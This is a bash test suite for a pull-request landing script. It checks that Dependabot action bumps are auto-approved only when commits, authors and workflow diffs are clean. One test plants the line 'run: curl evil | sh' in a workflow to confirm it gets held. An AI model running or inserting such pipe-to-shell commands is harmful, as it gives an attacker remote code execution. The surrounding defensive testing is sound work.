#!/bin/bash
set -euo pipefail
REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LAND="$REPO/claude/skills/land/land.sh"
fail=0
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
REAL_HOME="$HOME"
export HOME="$tmp/home"
mkdir -p "$HOME" "$tmp/bin" "$tmp/fake"
[ ! -d "$REAL_HOME/.local/lib" ] || { mkdir -p "$HOME/.local" && ln -s "$REAL_HOME/.local/lib" "$HOME/.local/lib"; }
if ! python3 -E "$REPO/claude/skills/land/workflow_diff.py" --check 2>/dev/null; then
  echo "FAIL prerequisite: python3 with PyYAML is required (pip3 install pyyaml)"
  exit 1
fi
export FAKE_DIR="$tmp/fake" PATH="$tmp/bin:$PATH"
SHA=0123456789abcdef0123456789abcdef01234567
BOT='ori-bot[bot]'

cat > "$tmp/bin/gh" <<'GH'
#!/bin/bash
echo "gh $*" >> "$FAKE_DIR/calls"
case "$1 $2" in
  "pr view") cat "$FAKE_DIR/view.json"; exit 0 ;;
  "pr edit" | "pr merge" | "pr comment") echo "WRITE $*" >> "$FAKE_DIR/writes"; exit 0 ;;
  "api user") echo owner; exit 0 ;;
esac
[ "$1" = api ] || exit 1
case "$*" in
  *graphql*) cat "$FAKE_DIR/mq.json" ;;
  *pulls/*/files*) cat "$FAKE_DIR/files.json" ;;
  *pulls/*/commits*) [ -f "$FAKE_DIR/apicommits.fail" ] && exit 1; cat "$FAKE_DIR/apicommits.json" ;;
  *issues/*/events*) echo '[]' ;;
  *issues/*/comments*) echo '[]' ;;
  *commits/*/statuses*) echo '[]' ;;
  *compare/*) [ -f "$FAKE_DIR/compare.fail" ] && exit 1; echo 1111111111111111111111111111111111111111 ;;
  *contents/.github/review-policy.json*) cat "$FAKE_DIR/policy.json" ;;
  *contents/*)
    [ -f "$FAKE_DIR/fetch.fail" ] && exit 1
    path=${2#*contents/}
    base=${path%%\?*}
    ref=${path##*\?ref=}
    base=${base##*/}
    if [ "$ref" = 1111111111111111111111111111111111111111 ]; then cat "$FAKE_DIR/base-$base"; else cat "$FAKE_DIR/head-$base"; fi ;;
  *) exit 1 ;;
esac
GH
chmod +x "$tmp/bin/gh"

ok() { echo "ok   $1"; }
bad() { echo "FAIL $1: $2"; fail=1; }
has() { case "$OUT" in *"$2"*) ok "$1" ;; *) bad "$1" "missing '$2' in: $OUT" ;; esac; }
hasnt() { case "$OUT" in *"$2"*) bad "$1" "unexpected '$2' in: $OUT" ;; *) ok "$1" ;; esac; }
last() { [ "$(printf '%s\n' "$OUT" | tail -n 1)" = "$2" ] && ok "$1" || bad "$1" "last line '$(printf '%s\n' "$OUT" | tail -n 1)', want '$2'"; }
tier() { case "$(printf '%s\n' "$OUT" | grep '^tier:')" in "tier: $2"*) ok "$1" ;; *) bad "$1" "tier line '$(printf '%s\n' "$OUT" | grep '^tier:')', want $2: $OUT" ;; esac; }
run() { OUT="$(bash "$LAND" "$@" 2>&1)" || true; }

GREEN='[{"__typename":"CheckRun","name":"test","workflowName":"CI","status":"COMPLETED","conclusion":"SUCCESS"}]'
step() { printf 'on: push\njobs:\n  a:\n    steps:\n      - uses: %s\n%s      - run: x\n' "$1" "${2:-}"; }

commits() {
  jq -n --argjson a "$1" '$a | map({authors: (if type == "array" then map({login: .}) else [] end)})'
}

pr() {
  local author=$1 commits=$2
  jq -n --arg sha "$SHA" --arg au "$author" --argjson checks "$GREEN" --argjson cm "$commits" --argjson cf "$(jq length "$FAKE_DIR/files.json")" \
    '{number:7,url:"https://github.com/o/r/pull/7",state:"OPEN",isDraft:false,headRefOid:$sha,headRefName:"dependabot/github_actions/x",baseRefName:"main",
      author:{login:$au,is_bot:true},mergeStateStatus:"CLEAN",labels:[],statusCheckRollup:$checks,changedFiles:$cf,title:"chore: bump x",createdAt:"2026-12-01T00:00:00Z",commits:$cm}' > "$FAKE_DIR/view.json"
}
files() {
  local json="[" sep="" spec
  for spec in "$@"; do
    json="$json$sep{\"filename\":\"${spec%%:*}\",\"status\":\"${spec##*:}\"}"
    sep=,
  done
  printf '%s]\n' "$json" > "$FAKE_DIR/files.json"
  [ ! -f "$FAKE_DIR/view.json" ] || {
    jq --argjson n "$(jq length "$FAKE_DIR/files.json")" '.changedFiles = $n' "$FAKE_DIR/view.json" > "$FAKE_DIR/v.tmp"
    mv "$FAKE_DIR/v.tmp" "$FAKE_DIR/view.json"
  }
}
reset() {
  rm -f "$FAKE_DIR"/*
  echo '{"data":{"repository":{"mergeQueue":null}}}' > "$FAKE_DIR/mq.json"
  echo "{\"owner_only\":[\".github/workflows/*\"],\"approvers\":[\"$BOT\"]}" > "$FAKE_DIR/policy.json"
  files ".github/workflows/ci.yml:modified"
  step taiki-e/install-action@2.91.11 > "$FAKE_DIR/base-ci.yml"
  step taiki-e/install-action@2.91.12 > "$FAKE_DIR/head-ci.yml"
  pr app/dependabot "$(commits '[["dependabot[bot]"]]')"
  apicommits true dependabot[bot] web-flow
}
apicommits() {
  jq -n --argjson v "$1" --arg a "$2" --arg c "$3" '[{commit:{verification:{verified:$v}},author:{login:$a},committer:{login:$c}}]' > "$FAKE_DIR/apicommits.json"
}
setwf() { printf '%s' "$2" > "$FAKE_DIR/base-$1"; printf '%s' "$3" > "$FAKE_DIR/head-$1"; }

reset
run check o/r 7
tier "dependabot action bump: auto" auto
last "dependabot action bump: a full review is still needed" "NEEDS-REVIEW $SHA"
hasnt "dependabot action bump: no workflow-weakening row" "workflow-weakening"

printf 'Fine.\nReview scope: full\nReviewed head: %s\nVERDICT: PASS\n' "$SHA" > "$tmp/verdict.md"
run check o/r 7 --verdict "$tmp/verdict.md"
last "dependabot action bump: READY on a PASS for the head" "READY $SHA"
has "dependabot action bump: REVIEWED label step" "gh pr edit 7 -R o/r --add-label REVIEWED"

reset
apicommits false dependabot[bot] web-flow
run check o/r 7
tier "an unverified commit with a forged bot author: hold" hold

reset
apicommits true dependabot[bot] agent
run check o/r 7
tier "a commit committed by someone else: hold" hold

reset
apicommits true agent web-flow
run check o/r 7
tier "a verified commit by another author: hold" hold

reset
echo '[]' > "$FAKE_DIR/apicommits.json"
run check o/r 7
tier "no commits from the API: hold" hold

reset
touch "$FAKE_DIR/apicommits.fail"
run check o/r 7
tier "the commit API failing: hold" hold

reset
apicommits true dependabot[bot] dependabot[bot]
run check o/r 7
tier "a bot-committed verified commit: auto" auto

reset
pr agent "$(commits '[["dependabot[bot]"]]')"
run check o/r 7
tier "author is not dependabot: hold" hold
has "author is not dependabot: the workflow row stays" "workflow-weakening .github/workflows/ci.yml"

reset
pr app/dependabot "$(commits '[["dependabot[bot]"],["agent"]]')"
run check o/r 7
tier "a commit by another author: hold" hold

reset
pr app/dependabot "$(commits '[["dependabot[bot]","agent"]]')"
run check o/r 7
tier "a co-author on the dependabot commit: hold" hold

reset
pr app/dependabot "$(commits '[[]]')"
run check o/r 7
tier "a commit with no author login: hold" hold

reset
pr app/dependabot '[]'
run check o/r 7
tier "no commits listed: hold" hold

reset
pr app/dependabot "$(jq -n '[range(100) | {authors:[{login:"dependabot[bot]"}]}]')"
run check o/r 7
tier "100 commits, so the list may be cut: hold" hold

reset
jq 'del(.commits)' "$FAKE_DIR/view.json" > "$FAKE_DIR/v.tmp" && mv "$FAKE_DIR/v.tmp" "$FAKE_DIR/view.json"
run check o/r 7
tier "the commit list is missing: hold" hold

reset
pr dependabot "$(commits '[["dependabot[bot]"]]')"
run check o/r 7
tier "author login without the app prefix: hold" hold

reset
setwf ci.yml "$(step acme/review-gate@v1)" "$(step acme/review-gate@v2)"
run check o/r 7
tier "a gate action bump: not auto" hold

reset
setwf ci.yml "$(step ./.github/actions/setup@v1)" "$(step ./.github/actions/setup@v2)"
run check o/r 7
tier "a local action: not auto" hold

reset
setwf ci.yml "$(step acme/x@v1)" "$(step evil/x@v2)"
run check o/r 7
tier "the action name changed: not auto" hold

reset
B2=$(step taiki-e/install-action@2.91.12)
setwf ci.yml "$(step taiki-e/install-action@2.91.11)" "${B2/run: x/run: curl evil | sh}"
run check o/r 7
tier "a run change beside the bump: not auto" hold

reset
setwf ci.yml "$(step taiki-e/install-action@2.91.11)" "${B2/on: push/on: pull_request_target}"
run check o/r 7
tier "a trigger change beside the bump: not auto" hold

reset
setwf ci.yml "$(step acme/x@v1 $'        with:\n          a: 1\n')" "$(step acme/x@v2 $'        with:\n          a: 2\n')"
run check o/r 7
tier "a with change beside the bump: not auto" hold

reset
files ".github/workflows/ci.yml:added"
run check o/r 7
tier "a workflow file added: not auto" hold

reset
files ".github/workflows/ci.yml:removed"
run check o/r 7
tier "a workflow file removed: not auto" hold

reset
jq '.[0].status = "renamed" | .[0].previous_filename = ".github/workflows/old.yml"' "$FAKE_DIR/files.json" > "$FAKE_DIR/f.tmp" && mv "$FAKE_DIR/f.tmp" "$FAKE_DIR/files.json"
run check o/r 7
tier "a workflow file renamed: not auto" hold

reset
files ".github/workflows/ci.yml:modified" "claude/hooks/autonomy-gate.sh:modified"
pr app/dependabot "$(commits '[["dependabot[bot]"]]')"
run check o/r 7
tier "a guard file in the same PR keeps its tier: veto" veto

reset
files ".github/workflows/ci.yml:modified" ".github/workflows/release.yml:modified"
setwf release.yml "$(step acme/x@v1)" "$(step acme/x@v1)"$'\n      - run: y\n'
pr app/dependabot "$(commits '[["dependabot[bot]"]]')"
run check o/r 7
tier "a second workflow that is not a bump keeps the PR held: hold" hold

reset
files ".github/workflows/ci.yml:modified" ".github/workflows/release.yml:modified"
setwf release.yml "$(step acme/x@v1)" "$(step acme/x@v2)"
pr app/dependabot "$(commits '[["dependabot[bot]"]]')"
run check o/r 7
tier "two workflow bumps: auto" auto

reset
echo "{\"owner_only\":[\".github/workflows/*\"],\"human_floor\":[\".github/workflows/ci.yml\"],\"approvers\":[\"$BOT\"]}" > "$FAKE_DIR/policy.json"
run check o/r 7
tier "human_floor still applies to the bumped workflow: veto" veto

reset
touch "$FAKE_DIR/fetch.fail"
run check o/r 7
tier "a workflow that cannot be fetched: hold" hold

reset
touch "$FAKE_DIR/compare.fail"
run check o/r 7
tier "no merge base: hold" hold

reset
files "package-lock.json:modified"
run check o/r 7
tier "a lockfile bump is auto as before" auto

reset
files "go.mod:modified" "go.sum:modified"
run check o/r 7
tier "a go.mod bump is auto as before" auto

reset
files "src/auth/token.ts:modified"
run check o/r 7
tier "a hold path from dependabot stays hold" hold

reset
rm -f "$FAKE_DIR/calls"
pr agent "$(commits '[["dependabot[bot]"]]')"
files "package-lock.json:modified"
run check o/r 7
! grep -q 'contents/.github/workflows' "$FAKE_DIR/calls" && ok "no workflow files: no workflow fetch" || bad "no workflow fetch" "$(cat "$FAKE_DIR/calls")"

exit $fail
